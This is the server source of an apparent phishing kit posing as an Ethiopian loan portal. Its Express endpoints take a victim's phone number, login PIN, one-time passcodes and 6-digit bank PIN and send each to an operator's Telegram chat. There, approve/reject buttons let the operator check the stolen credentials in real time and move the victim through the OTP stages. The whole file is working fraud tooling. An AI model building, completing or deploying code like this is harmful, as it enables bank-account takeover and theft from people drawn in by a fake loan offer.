require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const MIN_AMOUNT = 30000;
const MAX_AMOUNT = 500000;

const sessions = new Map();

app.use(express.json());
app.use(express.static(path.join(__dirname)));

function formatDateTime(date = new Date()) {
  return date.toLocaleString('en-US', {
    month: 'numeric',
    day: 'numeric',
    year: 'numeric',
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

function formatTimeOnly(date = new Date()) {
  return date.toLocaleTimeString('en-US', {
    hour: 'numeric',
    minute: '2-digit',
    second: '2-digit',
    hour12: true
  });
}

async function tg(method, body) {
  if (!BOT_TOKEN) return null;
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  return res.json();
}

async function sendAdminMessage(text, keyboard) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('TELEGRAM_BOT_TOKEN ወይም TELEGRAM_CHAT_ID ጠፍቷል');
    return { ok: false, skipped: true };
  }
  return tg('sendMessage', {
    chat_id: CHAT_ID,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

function getOrCreateSession(referenceId, data = {}) {
  const existing = sessions.get(referenceId) || {
    referenceId,
    fullNameCity: 'የአመልካች ስም',
    countryName: 'ኢትዮጵያ',
    countryCode: '+251',
    phone: '',
    purpose: 'የግል ጥቅም',
    monthlyIncome: 15000,
    amount: MIN_AMOUNT,
    durationMonths: 6,
    pin: '',
    otp: '',
    bankPin: '',
    status: 'PENDING_PIN'
  };
  const updated = { ...existing, ...data };
  sessions.set(referenceId, updated);
  return updated;
}

function buildLoginAttemptText(rec) {
  return [
    '📱 ETH ET - የመግቢያ ሙከራ',
    '',
    '🆕 አዲስ ተጠቃሚ',
    `👤 ሙሉ ስም / ከተማ: ${rec.fullNameCity}`,
    `📕 ሀገር: ${rec.countryName}`,
    `🌐 የሀገር ኮድ: ${rec.countryCode}`,
    `📱 ስልክ ቁጥር: ${rec.phone}`,
    `🔢 PIN: ${rec.pin}`,
    `💰 ብድር: ETP ${Number(rec.amount).toLocaleString()} (${rec.durationMonths} ወር)`,
    `⏰ ሰዓት: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ ተጠቃሚው ማረጋገጫ በመጠባበቅ ላይ ነው',
    '⏳ የማለቂያ ጊዜ: 5 ደቂቃ'
  ].join('\n');
}

function buildLoginApprovedText(rec) {
  return [
    '✅ መግቢያ ተፈቅዷል',
    '',
    '🆕 አዲስ ተጠቃሚ',
    `👤 ${rec.fullNameCity}`,
    `📕 ${rec.countryName}`,
    `📱 ${rec.phone}`,
    `🔒 ${rec.pin}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '✅ ሁኔታ: ተፈቅዷል',
    '➡️ ቀጣይ: የመጀመሪያ OTP (1/2)',
    `🕒 ${formatTimeOnly()}`
  ].join('\n');
}

function buildOtpText(rec) {
  return [
    '1️⃣ ETH ET - የመጀመሪያ OTP (ደረጃ 1/2)',
    '',
    '🆕 አዲስ ተጠቃሚ - የመጀመሪያ ማረጋገጫ',
    `👤 ሙሉ ስም / ከተማ: ${rec.fullNameCity}`,
    `🌐 የሀገር ኮድ: ${rec.countryCode}`,
    `📱 ስልክ ቁጥር: ${rec.phone}`,
    `🔒 የመጀመሪያ OTP ኮድ: ${rec.otp}`,
    `⏰ ሰዓት: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ የመጀመሪያውን OTP ያረጋግጡ:',
    '⏳ የማለቂያ ጊዜ: 5 ደቂቃ',
    '📝 ቀጣይ: ከማረጋገጫ በኋላ የ6-አሃዝ የባንክ PIN ይጠየቃል'
  ].join('\n');
}

function buildBankPinText(rec) {
  return [
    '🏦 ETH ET - የ6-አሃዝ የባንክ PIN (ደረጃ 2/2)',
    '',
    '🆕 አዲስ ተጠቃሚ - የባንክ PIN ማረጋገጫ',
    `👤 ሙሉ ስም / ከተማ: ${rec.fullNameCity}`,
    `🌐 የሀገር ኮድ: ${rec.countryCode}`,
    `📱 ስልክ ቁጥር: ${rec.phone}`,
    `🔒 የ6-አሃዝ የባንክ PIN: ${rec.bankPin}`,
    `⏰ ሰዓት: ${formatDateTime()}`,
    '',
    '━━━━━━━━━━━━━━━━━━━━',
    '',
    '⚠️ የ6-አሃዝ የባንክ PIN ያረጋግጡ:',
    '⏳ የማለቂያ ጊዜ: 5 ደቂቃ',
    '📝 ቀጣይ: ከማረጋገጫ በኋላ የመጨረሻ ፍቃድ'
  ].join('\n');
}

app.post('/api/submit-pin', async (req, res) => {
  try {
    const {
      referenceId,
      fullNameCity = 'የአመልካች ስም',
      countryName = 'ኢትዮጵያ',
      countryCode = '+251',
      phone,
      purpose = 'የግል ጥቅም',
      monthlyIncome = 15000,
      amount = MIN_AMOUNT,
      durationMonths = 6,
      pin
    } = req.body;

    const numericAmount = Number(amount);
    if (!Number.isFinite(numericAmount) || numericAmount < MIN_AMOUNT || numericAmount > MAX_AMOUNT) {
      return res.status(400).json({ ok: false, error: 'የብድር መጠን በ ETP 30,000 - 500,000 መካከል መሆን አለበት።' });
    }
    if (!/^\d{4}$/.test(String(pin || ''))) {
      return res.status(400).json({ ok: false, error: 'PIN 4-አሃዝ መሆን አለበት።' });
    }

    const rec = getOrCreateSession(referenceId, {
      fullNameCity,
      countryName,
      countryCode,
      phone,
      purpose,
      monthlyIncome: Number(monthlyIncome) || 0,
      amount: numericAmount,
      durationMonths,
      pin,
      status: 'PENDING_PIN'
    });

    await sendAdminMessage(buildLoginAttemptText(rec), [[
      { text: '✅ Correct', callback_data: `pin_ok:${rec.referenceId}` },
      { text: '❌ Wrong Credentials', callback_data: `pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'የአገልጋይ ስህተት ተፈጥሯል።' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { referenceId, otp } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'ክፍለ ጊዜው አልተገኘም።' });

    if (!/^\d{6}$/.test(String(otp || ''))) {
      return res.status(400).json({ ok: false, error: 'OTP 6-አሃዝ መሆን አለበት።' });
    }

    rec.otp = otp;
    rec.status = 'PENDING_OTP';

    await sendAdminMessage(buildOtpText(rec), [[
      { text: '✅ correct', callback_data: `otp_ok:${rec.referenceId}` },
      { text: '❌ Wrong code', callback_data: `otp_bad:${rec.referenceId}` },
      { text: '❌ Wrong pin', callback_data: `otp_pin_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'የአገልጋይ ስህተት ተፈጥሯል።' });
  }
});

app.post('/api/submit-bank-pin', async (req, res) => {
  try {
    const { referenceId, bankPin } = req.body;
    const rec = sessions.get(referenceId);
    if (!rec) return res.status(404).json({ ok: false, error: 'ክፍለ ጊዜው አልተገኘም።' });

    if (!/^\d{6}$/.test(String(bankPin || ''))) {
      return res.status(400).json({ ok: false, error: 'የባንክ PIN 6-አሃዝ መሆን አለበት።' });
    }

    rec.bankPin = bankPin;
    rec.status = 'PENDING_BANK_PIN';

    await sendAdminMessage(buildBankPinText(rec), [[
      { text: '✅ Correct', callback_data: `bank_ok:${rec.referenceId}` },
      { text: 'wrong pin ❌', callback_data: `bank_bad:${rec.referenceId}` }
    ]]);

    return res.json({ ok: true, status: rec.status });
  } catch (err) {
    console.error(err);
    return res.status(500).json({ ok: false, error: 'የአገልጋይ ስህተት ተፈጥሯል።' });
  }
});

app.get('/api/status/:referenceId', (req, res) => {
  const rec = sessions.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'አልተገኘም።' });
  return res.json({ ok: true, status: rec.status });
});

app.post('/api/admin-decision', (req, res) => {
  const { referenceId, decision } = req.body;
  const rec = sessions.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: 'አልተገኘም።' });

  const map = {
    pin_ok: 'PIN_APPROVED',
    pin_bad: 'PIN_WRONG',
    otp_ok: 'OTP_APPROVED',
    otp_bad: 'OTP_CODE_WRONG',
    otp_pin_bad: 'OTP_PIN_WRONG',
    bank_ok: 'COMPLETED',
    bank_bad: 'BANK_PIN_WRONG'
  };
  if (!map[decision]) return res.status(400).json({ ok: false, error: 'ልክ ያልሆነ ውሳኔ።' });

  rec.status = map[decision];
  return res.json({ ok: true, status: rec.status });
});

let lastUpdateId = 0;
async function pollTelegram() {
  if (!BOT_TOKEN) return;
  try {
    const data = await tg('getUpdates', {
      offset: lastUpdateId + 1,
      timeout: 15,
      allowed_updates: ['callback_query']
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;

        const [action, refId] = cb.data.split(':');
        const rec = sessions.get(refId);
        if (!rec) continue;

        if (action === 'pin_ok') {
          rec.status = 'PIN_APPROVED';
          await sendAdminMessage(buildLoginApprovedText(rec));
        }
        if (action === 'pin_bad') rec.status = 'PIN_WRONG';
        if (action === 'otp_ok') rec.status = 'OTP_APPROVED';
        if (action === 'otp_bad') rec.status = 'OTP_CODE_WRONG';
        if (action === 'otp_pin_bad') rec.status = 'OTP_PIN_WRONG';
        if (action === 'bank_ok') rec.status = 'COMPLETED';
        if (action === 'bank_bad') rec.status = 'BANK_PIN_WRONG';

        await tg('answerCallbackQuery', { callback_query_id: cb.id, text: 'ተዘምኗል' });
        if (cb.message) {
          await tg('editMessageReplyMarkup', {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            reply_markup: { inline_keyboard: [] }
          });
        }
      }
    }
  } catch (e) {
    console.error('የቴሌግራም ማጣራት ስህተት:', e.message);
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.listen(PORT, () => {
  console.log(`የኢትዮጵያ ብድር ፖርታል በ http://localhost:${PORT} ላይ እየሰራ ነው`);
  pollTelegram();
});
